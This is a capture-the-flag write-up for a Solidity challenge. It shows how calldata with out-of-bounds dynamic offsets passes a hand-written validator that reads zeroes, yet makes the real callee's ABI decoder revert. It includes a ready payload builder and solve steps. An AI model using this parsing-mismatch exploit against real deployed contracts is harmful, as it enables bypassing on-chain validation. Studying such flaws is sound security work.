# Infinity Send Analysis

## Core bug

The important top-level challenge flow is:

```solidity
function sendMoney(bytes calldata data) external {
    if (!validateCalldata(data)) revert Challenge__InvalidCalldata();

    (uint256 v, uint256 n, uint256 t) = _preflight();

    TOKEN.approve(MONEY_MOVES, STARTING_MONEY);
    (bool resp,) = MONEY_MOVES.call(data);

    _postcheck(resp, v, n, t);

    TOKEN.resetBalance();
}
```

And `_postcheck` marks the challenge as solved when the forwarded low-level call fails:

```solidity
if (!resp) {
    solved = true;
}
```

So the whole objective is to make calldata that passes validation but still causes `MONEY_MOVES.call(data)` to return `false`.

`Challenge.validateCalldata()` manually parses ABI-encoded calldata but does not perform any ABI bounds checks on the two dynamic offsets:

- `off1` for the recipient array
- `off2` for the amount array

It computes:

```solidity
let cd := add(data.offset, 4)

tokenAddress := calldataload(cd)

let off1 := calldataload(add(cd, 0x20))
let off2 := calldataload(add(cd, 0x40))
totalAmount := calldataload(add(cd, 0x60))

let arr1Pos := add(cd, off1)
let arr1Len := calldataload(arr1Pos)

let arr2Pos := add(cd, off2)
let arr2Len := calldataload(arr2Pos)

recipLen := arr1Len
amtLen := arr2Len

for { let i := 0 } lt(i, arr2Len) { i := add(i, 1) } {
    sum := add(sum, calldataload(add(arr2Pos, mul(add(i, 1), 0x20))))
}
```

and then applies:

```solidity
if (tokenAddress != address(TOKEN)) return false;
if (recipLen != amtLen) return false;
if (sum > STARTING_MONEY) return false;
if (sum != totalAmount) return false;
```

If either offset points past the end of calldata, `calldataload` returns `0` instead of reverting. That means the validator can be tricked into seeing:

- `arr1Len == 0`
- `arr2Len == 0`
- `sum == 0`
- `totalAmount == 0`

So the following checks all pass:

- token address matches `TOKEN`
- recipient length equals amount length
- `sum <= 1000e18`
- `sum == totalAmount`

## Why `MoneyMoves` should revert

The same malformed calldata is then forwarded with:

```solidity
(bool resp,) = MONEY_MOVES.call(data);
```

Unlike the challenge validator, a normal Solidity ABI decoder will reject dynamic offsets that point outside the calldata region for the function arguments. So the intended exploit is:

1. Build calldata with the correct function selector.
2. Put the correct token address in the first argument.
3. Set both dynamic offsets to large out-of-bounds values.
4. Set `totalAmount = 0`.
5. Keep calldata short so those offsets are invalid for the real decoder.

Then:

- `validateCalldata(data)` returns `true`
- `MONEY_MOVES.call(data)` returns `false` because decode reverts
- `_postcheck` sets `solved = true`

## Selector

The challenge checks:

```solidity
if (uint32(sig) ^ uint32(0xdeadbeef) != uint32(0x7e1ec59c)) return false;
```

So the required selector is:

```text
0xa0b37b73
```

## Minimal calldata shape

Use a standard 4-word ABI head only:

```text
0xa0b37b73
+ 32 bytes: token address
+ 32 bytes: off1 = 0x1000
+ 32 bytes: off2 = 0x2000
+ 32 bytes: totalAmount = 0
```

Important detail:

- Do not append valid array tails.
- Make the payload only long enough for the selector + 4 head words.

With that layout, the challenge reads both lengths from out-of-bounds calldata and gets zeroes, while `MoneyMoves` should reject the malformed offsets.

## Why `_validateSignature` does not stop this

`_validateSignature()` reuses the same unchecked offsets and lengths, then performs a `staticcall` to `MoneyMoves` with selector `0x4d88119a`, but it ignores the return value:

```solidity
let off1 := calldataload(add(cd, 0x20))
let off2 := calldataload(add(cd, 0x40))

let arr1Pos := add(cd, off1)
let arr1Len := calldataload(arr1Pos)
let arr2Pos := add(cd, off2)
let arr2Len := calldataload(arr2Pos)

...

pop(staticcall(...))
```

So even if that helper call fails, validation still succeeds.

## Proposed solve approach

1. Query the deployed challenge for `TOKEN()`.
2. Construct malformed calldata using selector `0xa0b37b73`.
3. Set:
   - `token = challenge.TOKEN()`
   - `off1 = 0x1000`
   - `off2 = 0x2000`
   - `totalAmount = 0`
4. Call `challenge.sendMoney(data)`.
5. Verify `challenge.isSolved()` is now `true`.

## Example builder logic

In Solidity / Foundry terms, the payload is:

```solidity
bytes memory data = abi.encodePacked(
    bytes4(0xa0b37b73),
    bytes32(uint256(uint160(address(token)))),
    bytes32(uint256(0x1000)),
    bytes32(uint256(0x2000)),
    bytes32(uint256(0))
);
```

Where `token` is `Challenge(challenge).TOKEN()`.

## Expected failure mode

This is not a token-balance exploit and not an approval exploit. The challenge is solved purely by making the validator and the real callee disagree about whether the calldata is valid.

The root issue is:

- manual ABI parsing without offset bounds checks
- forwarding the same raw calldata to a contract that performs stricter decoding
